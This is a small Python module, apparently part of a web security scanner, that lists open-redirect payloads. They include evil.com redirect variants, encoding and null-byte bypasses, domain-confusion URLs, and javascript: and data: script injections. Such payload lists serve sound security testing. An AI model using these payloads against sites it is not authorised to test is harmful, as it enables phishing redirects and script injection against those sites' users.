"""Open Redirect Module - Payloads"""
from typing import List, Dict

PAYLOADS: Dict[str, List[str]] = {
    "basic": ["https://evil.com", "//evil.com", "///evil.com", "/\\evil.com"],
    "protocol": ["javascript:alert(1)", "data:text/html,<script>alert(1)</script>"],
    "encoding": ["%2f%2fevil.com", "%252f%252fevil.com", "//evil%00.com"],
    "domain_bypass": [
        "https://trusted.com@evil.com", "https://evil.com?trusted.com",
        "https://trusted.com.evil.com", "//google.com%2f@evil.com",
    ],
}

def get_all_payloads() -> List[str]:
    result = []
    for category in PAYLOADS.values():
        result.extend(category)
    return result

def get_category(category: str) -> List[str]:
    return PAYLOADS.get(category, [])

__all__ = ['PAYLOADS', 'get_all_payloads', 'get_category']
